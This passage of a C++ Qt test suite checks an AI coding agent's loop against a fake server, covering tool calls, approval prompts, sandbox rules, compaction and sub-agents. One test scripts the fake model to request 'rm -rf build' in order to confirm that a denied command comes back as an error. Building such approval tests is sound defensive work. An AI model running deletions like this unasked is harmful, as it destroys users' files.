// Port of the original test/agent.test.ts: the real agent loop against a fake
// OpenAI-compatible server. The last two tests are additions of this port.

#include "FakeServer.h"
#include "TestUtil.h"

#include "core/Agent.h"
#include "core/Json.h"
#include "core/Context.h"
#include "core/Server.h"
#include "core/tools/Tools.h"

#include <QDateTime>
#include <QElapsedTimer>
#include <QMutex>

using namespace Smith;
using namespace TestUtil;

class TestAgent : public QObject {
  Q_OBJECT

private Q_SLOTS:
  void initTestCase();
  void cleanupTestCase();
  void init();

  void runsStreamedToolCallAndFeedsResultBack();
  void deniedToolCallIsReportedAsError();
  void invalidArgumentsComeBackAsError();
  void inlineThinkTagsBecomeReasoning();
  void reasoningAndModelSwitchesShowInRequests();
  void compactsWhenContextFills();
  void recoversFromContextOverflow();
  void stopsAfterMaxSteps();
  void readOnlyCallsRunInParallel();
  void parallelCallsAreCapped();
  void unsandboxedCommandsAlwaysAsk();
  void commandsLikeOneAllowedStopAsking();
  void screenshotCommandsFollowBashRules();
  void unreadableChunksAreReported();
  void streamSplitBeforeJsonIsRead();
  void messageTypedDuringToolCallIsDelivered();
  void messageTypedDuringAnswerKeepsTurnGoing();
  void subagentReportsBack();
  void outsideReadsAskOneAtATime();
  void subagentAsksThroughMainAgent();
  void subagentCanBeSentToWork();
  void imagesGoWithTheMessage();
  void imagesReadFileOpensAreShown();
  void planModeRefusesChangesAndSaysSo();
  void usageIsReportedPerCall();
  void sessionChangesCompareWithBefore();
  void deletesAndMovesCanBeUndone();
  void interruptStopsFurtherApprovals();
  void loadingConversationIsntRecorded();
  void resumedHistoryIsRepaired();
  void brokenToolArgumentsStayOutOfTheHistory();
  void everyToolCallIsLogged();
  void todoWriteAndReminder();
  void noReminderForTheUsersStepsOrAnOldList();
  void todoReminderCanBeTurnedOff();
  void checklistSurvivesResumeAndCompaction();
  void askUserOnlyWithAWayToAsk();
  void askUserWaitsForAnswer();
  void runLaterFilesAskAndAreReported();
  void protectRunLaterOff();

  // The config's settings.
  void configParamsGoWithRequests();
  void loopingResponsesAreStopped();
  void repeatedToolCallsAreStopped();
  void repeatsStillCountAfterCompacting();
  void toolNoticesShowOnce();
  void longSummariesAreShortened();
  void compactAtComesFromTheConfig();

  // Additions.
  void escInterruptsRunningCommand();
  void unreachableServerSaysWhy();

private:
  struct Harness {
    std::unique_ptr<Agent> agent;
    QMutex mutex;
    QList<AgentEvent> events;
    QStringList approvals;
    QList<HistoryChange> changes;

    QList<AgentEvent> snapshot() {
      QMutexLocker lock(&mutex);
      return events;
    }
  };

  std::unique_ptr<Harness> make(ApprovalDecision decision = ApprovalDecision::Allow, const std::function<void(AgentOptions&, Harness&)>& extra = {});

  std::unique_ptr<FakeServer> m_pFake;
  std::unique_ptr<TempDir> m_pDir;
};

#ifndef Q_MOC_RUN

namespace {

QString textOf(const QList<AgentEvent>& events, BlockKind kind) {
  QString text;
  for (const AgentEvent& event : events) {
    const auto* delta = std::get_if<Event::Delta>(&event);
    if (delta && delta->kind == kind) {
      text += delta->text;
    }
  }
  return text;
}

bool endsWithDone(const QList<AgentEvent>& events, DoneReason reason) {
  if (events.isEmpty()) {
    return false;
  }
  const auto* done = std::get_if<Event::Done>(&events.last());
  return done && done->reason == reason;
}

bool hasNotice(const QList<AgentEvent>& events, const QString& pattern) {
  for (const AgentEvent& event : events) {
    const auto* notice = std::get_if<Event::Notice>(&event);
    if (notice && matches(notice->text, pattern)) {
      return true;
    }
  }
  return false;
}

QJsonArray messagesOf(const QJsonObject& request) {
  return request.value("messages").toArray();
}

QJsonObject lastMessage(const QJsonObject& request) {
  return messagesOf(request).last().toObject();
}

QStringList toolResults(const QJsonObject& request) {
  QStringList out;
  for (const QJsonValue& message : messagesOf(request)) {
    if (message.toObject().value("role").toString() == "tool") {
      out << message.toObject().value("content").toString();
    }
  }
  return out;
}

QStringList toolNames(const QJsonObject& request) {
  QStringList names;
  for (const QJsonValue& tool : request.value("tools").toArray()) {
    names << tool.toObject().value("function").toObject().value("name").toString();
  }
  return names;
}

Message assistantCall(const QString& id, const QString& name, const QJsonObject& args) {
  const QJsonArray calls{QJsonObject{
      {"id", id}, {"type", "function"}, {"function", QJsonObject{{"name", name}, {"arguments", QString::fromUtf8(QJsonDocument(args).toJson(QJsonDocument::Compact))}}}}};
  return Message{{"role", "assistant"}, {"content", QJsonValue::Null}, {"tool_calls", calls}};
}

Message assistant(const QString& text) {
  return Message{{"role", "assistant"}, {"content", text}};
}

QJsonArray todoArray(const QList<QPair<QString, QString>>& todos) {
  QJsonArray out;
  for (const auto& [content, status] : todos) {
    out.append(QJsonObject{{"content", content}, {"status", status}});
  }
  return out;
}

// A read-only tool that takes 200 ms to run and records when it ran.
struct Timeline {
  QMutex mutex;
  QList<std::tuple<QString, qint64, qint64>> runs;
};

ToolDef slowTool(Timeline& timeline) {
  ToolDef tool;
  tool.name = "slow";
  tool.description = "test";
  tool.schema = Schema::object({{"label", Schema::string({})}}, {"label"});
  tool.readOnly = true;
  tool.summarize = [](const QJsonObject& input) { return input.value("label").toString(); };
  tool.run = [&timeline](const QJsonObject& input, const ToolContext&) {
    const qint64 start = QDateTime::currentMSecsSinceEpoch();
    QThread::msleep(200);
    QMutexLocker lock(&timeline.mutex);
    timeline.runs.append({input.value("label").toString(), start, QDateTime::currentMSecsSinceEpoch()});
    return ToolResult{"done " + input.value("label").toString()};
  };
  return tool;
}

} // namespace

void TestAgent::initTestCase() {
  m_pFake = std::make_unique<FakeServer>();
  m_pDir = std::make_unique<TempDir>(QDir::tempPath(), "agent-loop-");
}

void TestAgent::cleanupTestCase() {
  m_pFake.reset();
  m_pDir.reset();
}

void TestAgent::init() {
  m_pFake->clearRequests();
  m_pFake->setScript({});
}

std::unique_ptr<TestAgent::Harness> TestAgent::make(ApprovalDecision decision, const std::function<void(AgentOptions&, Harness&)>& extra) {
  auto harness = std::make_unique<Harness>();
  Harness* h = harness.get();
  AgentOptions options;
  options.server = std::make_shared<Server>(m_pFake->baseUrl(), "x");
  options.model = "fake";
  options.cwd = m_pDir->path();
  options.tools = defaultTools();
  options.systemPrompt = "test";
  options.onEvent = [h](const AgentEvent& event) {
    QMutexLocker lock(&h->mutex);
    h->events.append(event);
  };
  options.onHistory = [h](const HistoryChange& change) { h->changes.append(change); };
  options.approve = [h, decision](const ApprovalRequest& request) {
    QMutexLocker lock(&h->mutex);
    h->approvals << request.summary;
    return decision;
  };
  if (extra) {
    extra(options, *h);
  }
  harness->agent = std::make_unique<Agent>(options);
  return harness;
}

void TestAgent::runsStreamedToolCallAndFeedsResultBack() {
  QList<QJsonObject> first{QJsonObject{{"reasoning_content", "I should run it."}}};
  first << FakeServer::toolCallDeltas("bash", {{"command", "echo hello"}});
  m_pFake->setScript({
      FakeServer::stream(first, "tool_calls"),
      FakeServer::stream({QJsonObject{{"content", "It printed "}}, QJsonObject{{"content", "hello."}}}, "stop"),
  });
  auto h = make();
  h->agent->send("say hello", makeCancel());

  QCOMPARE(h->approvals, QStringList({"echo hello"}));
  bool sawEnd = false;
  for (const AgentEvent& event : h->events) {
    if (const auto* end = std::get_if<Event::ToolEnd>(&event)) {
      QCOMPARE(end->output, QString("hello"));
      QVERIFY(!end->isError);
      sawEnd = true;
    }
  }
  QVERIFY(sawEnd);

  // The second request carries the assistant tool call, its reasoning, and the tool result.
  const QJsonArray sent = messagesOf(m_pFake->requests()[1]);
  const QJsonObject call = sent[2].toObject();
  QCOMPARE(call.value("tool_calls").toArray()[0].toObject().value("function").toObject().value("arguments").toString(), QString("{\"command\":\"echo hello\"}"));
  QCOMPARE(call.value("reasoning_content").toString(), QString("I should run it."));
  QCOMPARE(sent[3].toObject(), QJsonObject({{"role", "tool"}, {"tool_call_id", "call_1"}, {"content", "hello"}}));

  QCOMPARE(textOf(h->events, BlockKind::Text), QString("It printed hello."));
  QVERIFY(endsWithDone(h->events, DoneReason::Stop));
  QCOMPARE(h->agent->messages().size(), 5);
  // Every message after the system prompt was reported for persistence.
  QCOMPARE(h->changes.size(), 4);
  for (const HistoryChange& change : h->changes) {
    QCOMPARE(change.type, HistoryChange::Type::Append);
  }
}

void TestAgent::deniedToolCallIsReportedAsError() {
  m_pFake->setScript({
      FakeServer::stream(FakeServer::toolCallDeltas("bash", {{"command", "rm -rf build"}}), "tool_calls"),
      FakeServer::text("OK, I won't."),
  });
  auto h = make(ApprovalDecision::Deny);
  h->agent->send("clean up", makeCancel());
  const QJsonObject tool = lastMessage(m_pFake->requests()[1]);
  QCOMPARE(tool.value("role").toString(), QString("tool"));
  QVERIFY_MATCH(tool.value("content").toString(), "^Error: The user declined");
}

void TestAgent::invalidArgumentsComeBackAsError() {
  const QJsonObject delta{{"tool_calls", QJsonArray{QJsonObject{{"index", 0},
                                                                {"id", "c1"},
                                                                {"type", "function"},
                                                                {"function", QJsonObject{{"name", "read_file"}, {"arguments", "{\"file\":\"x\"}"}}}}}}};
  m_pFake->setScript({FakeServer::stream({delta}, "tool_calls"), FakeServer::text("Retrying.")});
  auto h = make();
  h->agent->send("read x", makeCancel());
  QVERIFY_MATCH(lastMessage(m_pFake->requests()[1]).value("content").toString(), "Invalid arguments[\\s\\S]*path");
}

void TestAgent::inlineThinkTagsBecomeReasoning() {
  m_pFake->setScript({FakeServer::stream(
      {QJsonObject{{"content", "<thi"}}, QJsonObject{{"content", "nk>plan it</th"}}, QJsonObject{{"content", "ink>The answer."}}}, "stop")});
  auto h = make();
  h->agent->send("q", makeCancel());
  QCOMPARE(textOf(h->events, BlockKind::Reasoning), QString("plan it"));
  QCOMPARE(textOf(h->events, BlockKind::Text), QString("The answer."));
  QCOMPARE(messageText(h->agent->messages().last()), QString("The answer."));
}

void TestAgent::reasoningAndModelSwitchesShowInRequests() {
  m_pFake->setScript({FakeServer::text("a"), FakeServer::text("b")});
  auto h = make(ApprovalDecision::Allow, [](AgentOptions& options, Harness&) { options.reasoning = "high"; });
  h->agent->send("one", makeCancel());
  h->agent->setModel("other-model", std::nullopt);
  h->agent->setReasoning("off");
  h->agent->send("two", makeCancel());

  const QJsonObject first = m_pFake->requests()[0];
  const QJsonObject second = m_pFake->requests()[1];
  QCOMPARE(first.value("reasoning_effort").toString(), QString("high"));
  QCOMPARE(first.value("chat_template_kwargs").toObject(), QJsonObject({{"enable_thinking", true}, {"reasoning_effort", "high"}}));
  QCOMPARE(second.value("model").toString(), QString("other-model"));
  QVERIFY(!second.contains("reasoning_effort"));
  QCOMPARE(second.value("chat_template_kwargs").toObject(), QJsonObject({{"enable_thinking", false}}));
}

void TestAgent::compactsWhenContextFills() {
  Messages history;
  for (int i = 0; i < 6; i++) {
    history << userMessage(QString("question %1 ").arg(i) + QString(1500, 'x'));
    history << assistant(QString("answer %1 ").arg(i) + QString(1500, 'y'));
  }
  m_pFake->setScript({FakeServer::plain("<think>hmm</think>Summary: the user asked six questions."), FakeServer::text("Done.")});
  auto h = make(ApprovalDecision::Allow, [&](AgentOptions& options, Harness&) {
    options.history = history;
    options.contextSize = 4000;
  });
  h->agent->send("latest question", makeCancel());

  // The first request is the non-streamed summary of the older messages.
  const QJsonObject summary = m_pFake->requests()[0];
  QVERIFY(!summary.contains("stream"));
  QVERIFY_MATCH(messagesOf(summary)[1].toObject().value("content").toString(), "question 0");
  QVERIFY_MATCH(messagesOf(summary)[0].toObject().value("content").toString(), "## Done \\(don't redo\\)\n[^#]*## Tried and failed");

  // The real request starts with the summary and keeps the latest question.
  const QJsonArray sent = messagesOf(m_pFake->requests()[1]);
  QVERIFY(sent[1].toObject().value("content").toString().startsWith(SUMMARY_PREFIX + "Summary: the user asked six questions."));
  QVERIFY_MATCH(sent.last().toObject().value("content").toString(), "latest question");
  QVERIFY(sent.size() < history.size());
  bool replaced = false;
  for (const HistoryChange& change : h->changes) {
    replaced = replaced || change.type == HistoryChange::Type::Replace;
  }
  QVERIFY(replaced);
  QVERIFY(hasNotice(h->events, "Summarized"));
}

void TestAgent::recoversFromContextOverflow() {
  const QString filler(4000, 'w');
  const Messages history = {
      userMessage("first task " + filler),
      assistant("did the first task " + filler),
      userMessage("second task " + filler),
      assistant("did the second task " + filler),
  };
  m_pFake->setScript({
      FakeServer::failure(400, QJsonObject{{"code", 400},
                                           {"message", "the request exceeds the available context size, try increasing it"},
                                           {"type", "exceed_context_size_error"},
                                           {"n_prompt_tokens", 9000},
                                           {"n_ctx", 8192}}),
      FakeServer::plain("Summary of the two tasks."),
      FakeServer::text("OK."),
  });
  auto h = make(ApprovalDecision::Allow, [&](AgentOptions& options, Harness&) { options.history = history; });
  h->agent->send("third task", makeCancel());

  QCOMPARE(m_pFake->requests().size(), 3);
  QVERIFY(messagesOf(m_pFake->requests()[2])[1].toObject().value("content").toString().startsWith(SUMMARY_PREFIX));
  QVERIFY(endsWithDone(h->events, DoneReason::Stop));
  // The server's n_ctx was learned from the error.
  std::optional<int> limit;
  for (const AgentEvent& event : h->events) {
    if (const auto* context = std::get_if<Event::Context>(&event)) {
      limit = context->limit;
    }
  }
  QCOMPARE(limit, std::optional<int>(8192));
}

void TestAgent::stopsAfterMaxSteps() {
  // A model that keeps calling tools and never answers.
  auto glob = [](const QString& id) { return FakeServer::stream(FakeServer::toolCallDeltas("glob", {{"pattern", "*.none"}}, id), "tool_calls"); };
  m_pFake->setScript({glob("a"), glob("b"), glob("c")});
  auto h = make(ApprovalDecision::Allow, [](AgentOptions& options, Harness&) { options.maxSteps = 2; });
  h->agent->send("loop", makeCancel());

  QCOMPARE(m_pFake->requests().size(), 2);
  QVERIFY(endsWithDone(h->events, DoneReason::MaxSteps));
  QVERIFY(hasNotice(h->events, "Stopped after 2 model calls[\\s\\S]*maxSteps"));

  m_pFake->setScript({FakeServer::text("finished")});
  h->agent->send("continue", makeCancel());
  QVERIFY(endsWithDone(h->events, DoneReason::Stop));
}

void TestAgent::readOnlyCallsRunInParallel() {
  Timeline timeline;
  m_pFake->setScript({
      FakeServer::stream({FakeServer::callDelta(0, "c1", "slow", {{"label", "first"}}), FakeServer::callDelta(1, "c2", "slow", {{"label", "second"}})},
                         "tool_calls"),
      FakeServer::text("ok"),
  });
  auto h = make(ApprovalDecision::Allow, [&](AgentOptions& options, Harness&) { options.tools << slowTool(timeline); });
  h->agent->send("go", makeCancel());

  QCOMPARE(timeline.runs.size(), 2);
  const auto [nameA, startA, endA] = timeline.runs[0];
  const auto [nameB, startB, endB] = timeline.runs[1];
  QVERIFY2(startA < endB && startB < endA, "the two runs overlapped");
  QCOMPARE(toolResults(m_pFake->requests()[1]), QStringList({"done first", "done second"}));
  QCOMPARE(m_pFake->requests()[0].value("parallel_tool_calls").toBool(), true);
}

void TestAgent::toolNoticesShowOnce() {
  ToolDef blocked;
  blocked.name = "blocked";
  blocked.description = "test";
  blocked.schema = Schema::object({}, {});
  blocked.readOnly = true;
  blocked.run = [](const QJsonObject&, const ToolContext&) {
    ToolResult result = ToolResult::error("rg: command not found");
    result.notice = "Commands can't run rg. Add it to sandbox.show.";
    return result;
  };
  m_pFake->setScript({
      FakeServer::stream({FakeServer::callDelta(0, "c1", "blocked", {}), FakeServer::callDelta(1, "c2", "blocked", {})}, "tool_calls"),
      FakeServer::stream({FakeServer::callDelta(0, "c3", "blocked", {})}, "tool_calls"),
      FakeServer::text("ok"),
  });
  auto h = make(ApprovalDecision::Allow, [&](AgentOptions& options, Harness&) { options.tools << blocked; });
  h->agent->send("go", makeCancel());

  int shown = 0;
  for (const AgentEvent& event : h->events) {
    const auto* notice = std::get_if<Event::Notice>(&event);
    shown += notice && notice->level == NoticeLevel::Warn && notice->text.contains("sandbox.show") ? 1 : 0;
  }
  QCOMPARE(shown, 1);
  // The model gets only the output; the notice is for the user.
  QVERIFY_NO_MATCH(toolResults(m_pFake->requests()[1]).join('\n'), "sandbox\\.show");
}

void TestAgent::parallelCallsAreCapped() {
  Timeline timeline;
  const int count = 20;
  QList<QJsonObject> deltas;
  QStringList expected;
  for (int i = 0; i < count; i++) {
    deltas << FakeServer::callDelta(i, QString("c%1").arg(i), "slow", {{"label", QString::number(i)}});
    expected << QString("done %1").arg(i);
  }
  m_pFake->setScript({FakeServer::stream(deltas, "tool_calls"), FakeServer::text("ok")});
  auto h = make(ApprovalDecision::Allow, [&](AgentOptions& options, Harness&) { options.tools << slowTool(timeline); });
  h->agent->send("go", makeCancel());

  QCOMPARE(timeline.runs.size(), count);
  // The most runs under way at any one start.
  int most = 0;
  for (const auto& [name, start, end] : timeline.runs) {
    int together = 0;
    for (const auto& [otherName, otherStart, otherEnd] : timeline.runs) {
      if (otherStart <= start && start < otherEnd) {
        together++;
      }
    }
    most = std::max(most, together);
  }
  QVERIFY2(most > 1 && most <= 8, qPrintable(QString("%1 ran at once").arg(most)));
  QCOMPARE(toolResults(m_pFake->requests()[1]), expected);
}

void TestAgent::commandsLikeOneAllowedStopAsking() {
  auto run = [](const QString& id, const QString& command) { return FakeServer::stream({FakeServer::callDelta(0, id, "bash", {{"command", command}})}, "tool_calls"); };
  m_pFake->setScript({
      run("b1", "echo one"),
      run("b2", "echo one more"),
      run("b3", "echo one; echo four"),
      run("b4", "printf nope"),
      FakeServer::text("Done."),
  });
  QStringList asked;
  QStringList saved;
  auto h = make(ApprovalDecision::Allow, [&](AgentOptions& options, Harness&) {
    options.alwaysAllowed = std::make_shared<AllowedTools>();
    options.alwaysAllowed->setConfigured({}, {"bash:printf"});
    options.alwaysAllowed->setRemembered({}, [&](const QStringList& rules) { saved = rules; });
    options.approve = [&](const ApprovalRequest& request) {
      asked << QString("%1|%2|%3").arg(request.summary, request.similar, request.remembered ? "kept" : "session");
      return ApprovalDecision::AllowSimilar;
    };
  });
  h->agent->send("go", makeCancel());

  // No sandbox here, where every command asks: one allowed kind of command is the exception.
  // Two commands in one aren't that kind, and aren't offered a rule of their own.
  QCOMPARE(asked, QStringList({"echo one|echo one|kept", "echo one; echo four||kept"}));
  QCOMPARE(saved, QStringList({"bash:echo one"}));
  const QJsonArray sent = messagesOf(m_pFake->requests()[4]);
  QVERIFY_MATCH(sent[sent.size() - 1].toObject().value("content").toString(), "config file doesn't allow this");
}

void TestAgent::screenshotCommandsFollowBashRules() {
  auto shot = [](const QString& id, const QString& command) {
    return FakeServer::stream({FakeServer::callDelta(0, id, SCREENSHOT_TOOL, {{"command", command}})}, "tool_calls");
  };
  m_pFake->setScript({
      shot("s1", "printf x"),
      shot("s2", "make run"),
      FakeServer::text("Done."),
  });
  QStringList asked;
  auto h = make(ApprovalDecision::Allow, [&](AgentOptions& options, Harness&) {
    options.tools << screenshotTool();
    options.alwaysAllowed = std::make_shared<AllowedTools>();
    options.alwaysAllowed->setConfigured({}, {"bash:printf"});
    options.approve = [&](const ApprovalRequest& request) {
      asked << QString("%1|%2").arg(request.summary, request.similar);
      return ApprovalDecision::Deny;
    };
  });
  h->agent->send("go", makeCancel());

  // A command bash may not run, screenshot may not either; one it may is offered as a rule like bash's.
  QVERIFY_MATCH(toolResults(m_pFake->requests()[1]).join("\n"), "config file doesn't allow this");
  QCOMPARE(asked, QStringList({"make run|make run"}));
}

void TestAgent::unsandboxedCommandsAlwaysAsk() {
  auto script = [&]() {
    m_pFake->setScript({
        FakeServer::stream(FakeServer::toolCallDeltas("bash", {{"command", "echo one"}}), "tool_calls"),
        FakeServer::stream(FakeServer::toolCallDeltas("bash", {{"command", "echo two"}}), "tool_calls"),
        FakeServer::text("ok"),
    });
  };
  QList<bool> offered;
  auto always = [&](AgentOptions& options, Harness&) {
    options.approve = [&](const ApprovalRequest& request) {
      offered << request.canAllowAlways;
      return ApprovalDecision::AllowAlways;
    };
  };

  // No sandbox: "always" isn't on offer, and answering it anyway allows only that call.
  script();
  make(ApprovalDecision::Allow, always)->agent->send("go", makeCancel());
  QCOMPARE(offered, QList<bool>({false, false}));

  // A grant made elsewhere (a session shared with a sub-agent) doesn't count either.
  script();
  offered.clear();
  make(ApprovalDecision::Allow, [&](AgentOptions& options, Harness& harness) {
    always(options, harness);
    options.alwaysAllowed = std::make_shared<AllowedTools>();
    options.alwaysAllowed->insert("bash");
  })->agent->send("go", makeCancel());
  QCOMPARE(offered.size(), 2);

  // In a sandbox, the first answer covers the second call.
  std::shared_ptr<Sandbox> bwrap;
  try {
    bwrap = Sandbox::create(SandboxOptions{});
  } catch (const SmithError&) {
    // bwrap is not available.
  }
  if (bwrap) {
    script();
    offered.clear();
    make(ApprovalDecision::Allow, [&](AgentOptions& options, Harness& harness) {
      always(options, harness);
      options.sandbox = bwrap;
    })->agent->send("go", makeCancel());
    bwrap->dispose();
    QCOMPARE(offered, QList<bool>({true}));
  }
}

void TestAgent::unreadableChunksAreReported() {
  m_pFake->setScript({FakeServer::stream({QJsonObject{{"content", "Hello"}}, FakeServer::garbled(), QJsonObject{{"content", " there"}}}, "stop")});
  auto h = make();
  h->agent->send("hi", makeCancel());
  QCOMPARE(textOf(h->events, BlockKind::Text), QString("Hello there"));
  QVERIFY(hasNotice(h->events, "sent 1 chunk that couldn't be read as JSON; it was skipped"));
  QVERIFY(endsWithDone(h->events, DoneReason::Stop));

  m_pFake->setScript({FakeServer::text("fine")});
  auto clean = make();
  clean->agent->send("hi", makeCancel());
  QVERIFY(!hasNotice(clean->events, "couldn't be read as JSON"));
}

void TestAgent::streamSplitBeforeJsonIsRead() {
  m_pFake->setScript({FakeServer::split(FakeServer::stream({QJsonObject{{"content", "Hello"}}, QJsonObject{{"content", " there"}}}, "stop"))});
  auto h = make();
  h->agent->send("hi", makeCancel());
  QCOMPARE(textOf(h->events, BlockKind::Text), QString("Hello there"));
  QVERIFY(endsWithDone(h->events, DoneReason::Stop));
}

void TestAgent::messageTypedDuringToolCallIsDelivered() {
  m_pFake->setScript({
      FakeServer::stream(FakeServer::toolCallDeltas("glob", {{"pattern", "*.none"}}), "tool_calls"),
      FakeServer::text("adjusted"),
  });
  Agent* agentRef = nullptr;
  auto h = make(ApprovalDecision::Allow, [&](AgentOptions& options, Harness& harness) {
    options.onEvent = [&harness, &agentRef](const AgentEvent& event) {
      {
        QMutexLocker lock(&harness.mutex);
        harness.events.append(event);
      }
      if (std::holds_alternative<Event::ToolStart>(event) && agentRef) {
        agentRef->queue("actually, only look in src/");
      }
    };
  });
  agentRef = h->agent.get();
  h->agent->send("find things", makeCancel());

  const QJsonArray sent = messagesOf(m_pFake->requests()[1]);
  QCOMPARE(sent[sent.size() - 2].toObject().value("role").toString(), QString("tool"));
  QCOMPARE(sent.last().toObject(), QJsonObject({{"role", "user"}, {"content", "actually, only look in src/"}}));
  bool delivered = false;
  for (const AgentEvent& event : h->events) {
    const auto* message = std::get_if<Event::UserMessage>(&event);
    delivered = delivered || (message && message->text == "actually, only look in src/");
  }
  QVERIFY(delivered);
  QVERIFY(h->agent->queuedMessages().isEmpty());
}

void TestAgent::messageTypedDuringAnswerKeepsTurnGoing() {
  m_pFake->setScript({FakeServer::text("Here is my answer."), FakeServer::text("Updated answer.")});
  Agent* agentRef = nullptr;
  bool queued = false;
  auto h = make(ApprovalDecision::Allow, [&](AgentOptions& options, Harness& harness) {
    options.onEvent = [&harness, &agentRef, &queued](const AgentEvent& event) {
      {
        QMutexLocker lock(&harness.mutex);
        harness.events.append(event);
      }
      if (std::holds_alternative<Event::Delta>(event) && !queued && agentRef) {
        queued = true;
        agentRef->queue("also mention the tests");
      }
    };
  });
  agentRef = h->agent.get();
  h->agent->send("answer", makeCancel());
  QCOMPARE(m_pFake->requests().size(), 2);
  QCOMPARE(lastMessage(m_pFake->requests()[1]), QJsonObject({{"role", "user"}, {"content", "also mention the tests"}}));
  QVERIFY(endsWithDone(h->events, DoneReason::Stop));
}

void TestAgent::subagentReportsBack() {
  m_pFake->setScript({
      FakeServer::stream(FakeServer::toolCallDeltas("task", {{"description", "find config"}, {"prompt", "Where is the port configured?"}}), "tool_calls"),
      // The sub-agent's own requests: it searches, then reports.
      FakeServer::stream(FakeServer::toolCallDeltas("grep", {{"pattern", "port"}}, "s1"), "tool_calls"),
      FakeServer::text("The port is set in config/server.ts:12."),
      FakeServer::text("It's in config/server.ts."),
  });
  auto h = make(ApprovalDecision::Allow, [](AgentOptions& options, Harness&) { options.subagentPrompt = "SUBAGENT PROMPT"; });
  h->agent->send("where is the port set?", makeCancel());

  const QJsonObject child = m_pFake->requests()[1];
  QCOMPARE(messagesOf(child)[0].toObject().value("content").toString(), QString("SUBAGENT PROMPT"));
  QCOMPARE(messagesOf(child).size(), 2);
  QCOMPARE(messagesOf(child)[1].toObject(), QJsonObject(userMessage("Where is the port configured?")));
  QStringList childTools = toolNames(child);
  childTools.sort();
  QVERIFY2(childTools == QStringList({"glob", "grep", "list_files", "read_file"}), "read-only tools only, no nested task tool");

  const QJsonObject parentAfter = m_pFake->requests()[3];
  QCOMPARE(lastMessage(parentAfter).value("content").toString(), QString("The port is set in config/server.ts:12."));
  QVERIFY2(!QJsonDocument(parentAfter).toJson().contains("s1"), "the sub-agent's own tool calls stay out of the main conversation");
  bool activity = false;
  for (const AgentEvent& event : h->events) {
    const auto* progress = std::get_if<Event::Activity>(&event);
    activity = activity || (progress && matches(progress->text, "find config › grep"));
  }
  QVERIFY(activity);
}

void TestAgent::outsideReadsAskOneAtATime() {
  write(m_pDir->file("inside.txt"), "in\n");
  m_pFake->setScript({
      FakeServer::stream({FakeServer::callDelta(0, "r1", "read_file", {{"path", "inside.txt"}}),
                          FakeServer::callDelta(1, "r2", "read_file", {{"path", "/etc/hostname"}}),
                          FakeServer::callDelta(2, "r3", "read_file", {{"path", "/etc/os-release"}})},
                         "tool_calls"),
      FakeServer::text("read them"),
  });
  QMutex mutex;
  QList<QPair<QString, QString>> asked;
  int open = 0;
  bool overlapped = false;
  auto h = make(ApprovalDecision::Allow, [&](AgentOptions& options, Harness&) {
    options.approve = [&](const ApprovalRequest& request) {
      {
        QMutexLocker lock(&mutex);
        overlapped = overlapped || open > 0;
        open++;
        asked.append({request.summary, request.note});
      }
      QThread::msleep(50);
      QMutexLocker lock(&mutex);
      open--;
      return ApprovalDecision::AllowAlways;
    };
  });
  h->agent->send("read", makeCancel());

  // The two outside reads resolve their paths in parallel, so either may ask first.
  QVERIFY2(asked.size() == 1, "asked once, then always-allowed");
  QVERIFY_MATCH(asked[0].first, "^/etc/(hostname|os-release)$");
  QCOMPARE(asked[0].second, QString("Reads outside the project folder."));
  QVERIFY(!overlapped);
  const QStringList results = toolResults(m_pFake->requests()[1]);
  QVERIFY_MATCH(results[0], "^1\\tin");
  for (const QString& result : results) {
    QVERIFY2(!result.startsWith("Error"), qPrintable(result));
  }
}

void TestAgent::interruptStopsFurtherApprovals() {
  m_pFake->setScript({
      FakeServer::stream({FakeServer::callDelta(0, "r1", "read_file", {{"path", "/etc/hostname"}}),
                          FakeServer::callDelta(1, "r2", "read_file", {{"path", "/etc/os-release"}})},
                         "tool_calls"),
      FakeServer::text("unused"),
  });
  const CancelPtr cancel = makeCancel();
  std::atomic<int> asked{0};
  auto h = make(ApprovalDecision::Allow, [&](AgentOptions& options, Harness&) {
    // The user presses esc at the first prompt, while the other read waits to ask.
    options.approve = [&](const ApprovalRequest&) {
      asked++;
      QThread::msleep(50);
      cancel->cancel();
      return ApprovalDecision::Deny;
    };
  });
  h->agent->send("read", cancel);
  QCOMPARE(asked.load(), 1);
}

void TestAgent::imagesGoWithTheMessage() {
  const QList<Image> images{Image{"shot.png", "image/png", QByteArray("\x89PNG....")}};
  m_pFake->setScript({FakeServer::text("A login form."), FakeServer::text("Yes.")});
  auto h = make();
  h->agent->send("what is this?", makeCancel(), images);
  const QJsonArray parts = lastMessage(m_pFake->requests()[0]).value("content").toArray();
  QCOMPARE(parts.size(), 3);
  QCOMPARE(parts[0].toObject().value("text").toString(), QString("what is this?"));
  // Named, so the model doesn't go looking for the file.
  QVERIFY_MATCH(parts[1].toObject().value("text").toString(), "^\\[The image shot\\.png, attached here");
  QCOMPARE(messageText(lastMessage(m_pFake->requests()[0])), QString("what is this?"));
  QVERIFY(parts[2].toObject().value("image_url").toObject().value("url").toString().startsWith("data:image/png;base64,"));
  // It stays in the conversation for the turns after.
  h->agent->send("sure?", makeCancel());
  QVERIFY(hasImages(messagesOf(m_pFake->requests()[1])[1].toObject()));

  // A server that refuses the request: the picture goes, the words stay, and the next request can work.
  m_pFake->setScript({FakeServer::failure(400, QJsonObject{{"message", "image input is not supported"}}), FakeServer::text("OK.")});
  auto refused = make();
  QVERIFY_THROWS_MATCH(refused->agent->send("and this?", makeCancel(), images), "image input is not supported");
  const Messages left = refused->agent->messages();
  QCOMPARE(left.size(), 2);
  QCOMPARE(left[1], userMessage("and this?"));
  bool told = false;
  for (const AgentEvent& event : refused->events) {
    const auto* notice = std::get_if<Event::Notice>(&event);
    told = told || (notice && notice->text.contains("pictures were taken out"));
  }
  QVERIFY(told);
}

void TestAgent::imagesReadFileOpensAreShown() {
  QFile png(m_pDir->file("render.png"));
  QVERIFY(png.open(QIODevice::WriteOnly));
  png.write(QByteArray("\x89PNG\r\n\x1a\n....", 12));
  png.close();
  auto look = [](const QString& id) { return FakeServer::stream({FakeServer::callDelta(0, id, "read_file", {{"path", "render.png"}})}, "tool_calls"); };

  // The result says where the picture is; the picture comes in a message after it.
  m_pFake->setScript({look("r1"), FakeServer::text("The label overlaps the road.")});
  auto h = make();
  h->agent->send("does the render look right?", makeCancel());
  QCOMPARE(m_pFake->requests().size(), 2);
  const QJsonArray sent = messagesOf(m_pFake->requests()[1]);
  QCOMPARE(sent[sent.size() - 2].toObject().value("role").toString(), QString("tool"));
  QVERIFY_MATCH(sent[sent.size() - 2].toObject().value("content").toString(), "^render\\.png is an image \\(PNG image, 1 kB\\)");
  const QJsonObject shown = sent.last().toObject();
  QVERIFY(hasImages(shown));
  QVERIFY(messageText(shown).startsWith(SHOWN_IMAGES));

